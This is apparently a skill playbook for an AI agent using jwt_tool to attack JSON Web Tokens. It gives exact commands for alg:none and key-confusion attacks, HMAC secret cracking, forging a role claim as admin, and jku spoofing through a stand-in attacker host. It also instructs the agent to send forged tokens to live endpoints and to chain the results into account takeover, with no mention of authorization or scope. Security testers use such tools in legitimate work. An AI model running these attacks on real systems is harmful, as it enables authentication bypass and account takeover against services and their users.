---
name: jwt_tool
description: Exact jwt_tool command structure for JWT analysis, attacks (alg confusion, none, key crack), and tampering.
---

# jwt_tool CLI Playbook

Official docs:
- https://github.com/ticarpi/jwt_tool
- https://github.com/ticarpi/jwt_tool/wiki

Canonical syntax:
`python3 jwt_tool.py <JWT> [flags]`

Purpose: decode, analyze, tamper, and attack JSON Web Tokens (alg=none, key confusion, weak-secret cracking, claim tampering, replay).

High-signal flags:
- (no flag) decode and display the token
- `-M <mode>` scanning mode: `pb` playbook, `at` all tests, `cc` cracking, `er` errors
- `-X <attack>` exploit: `a` (alg:none), `n` (null sig), `k` (key confusion HS/RS), `i` (inject), `s` (spoof)
- `-C -d <wordlist>` crack HMAC secret with dictionary
- `-C -p <secret>` test a specific secret
- `-S <alg>` set/override algorithm (e.g., `hs256`)
- `-k <pubkey.pem>` public key for RS->HS key-confusion attacks
- `-pk <privkey.pem>` private key for signing
- `-I` inject/modify claims; `-pc <claim> -pv <value>` set payload claim/value; `-hc/-hv` header claim/value
- `-T` interactive tamper mode
- `-V -jw <jwks.json>` verify against JWKS; `-ju <url>` JWKS URL (jku tests)
- `-rh <header>` / `-rc <cookie>` for request-based replay
- `-t <url>` target URL for sending tampered tokens; `-rr` show request/response

Agent-safe baseline (analysis first):
`python3 jwt_tool.py "$JWT" -M pb`

Common patterns:
- Decode/inspect:
  `python3 jwt_tool.py "$JWT"`
- Run all known attacks (playbook against a target):
  `python3 jwt_tool.py "$JWT" -M at -t https://target.tld/api/me -rh "Authorization: Bearer "`
- alg:none attack:
  `python3 jwt_tool.py "$JWT" -X a`
- Crack weak HMAC secret:
  `python3 jwt_tool.py "$JWT" -C -d jwt.secrets.list`
- Verify a guessed secret:
  `python3 jwt_tool.py "$JWT" -C -p 'secret123'`
- RS256 -> HS256 key confusion (sign with public key as HMAC secret):
  `python3 jwt_tool.py "$JWT" -X k -pk public.pem`
- Tamper a claim and re-sign:
  `python3 jwt_tool.py "$JWT" -I -pc role -pv admin -S hs256 -p 'secret'`
- jku/x5u spoofing tests:
  `python3 jwt_tool.py "$JWT" -X s -ju https://attacker/jwks.json`

Critical correctness rules:
- Always decode/analyze (`-M pb`) before attacking to understand alg, claims, and kid.
- For automated sending (`-t`), set the correct `-rh`/`-rc` so the token lands where the app reads it.
- Key confusion requires the server's actual RSA public key (`-pk`/`-k`).
- Treat secret cracking results as confirmed only after a successful forged-token request.

Usage rules:
- Validate forged tokens against the live endpoint (`-t ... -rr`) to confirm acceptance.
- Use targeted `-X` attacks once analysis reveals the likely weakness.
- Keep wordlists reasonable for cracking; large lists are slow.

Failure recovery:
- If forged tokens are rejected, recheck alg, `kid`, audience/issuer claims, and token placement.
- If key confusion fails, ensure you used the exact PEM public key and correct format.
- If cracking finds nothing, try larger/targeted wordlists or rule-based candidates.

For exploitation theory and validation, load skill `authentication_jwt`; for chaining to takeover, `account_takeover`.

If uncertain, query web_search with:
`site:github.com ticarpi/jwt_tool wiki <attack>`
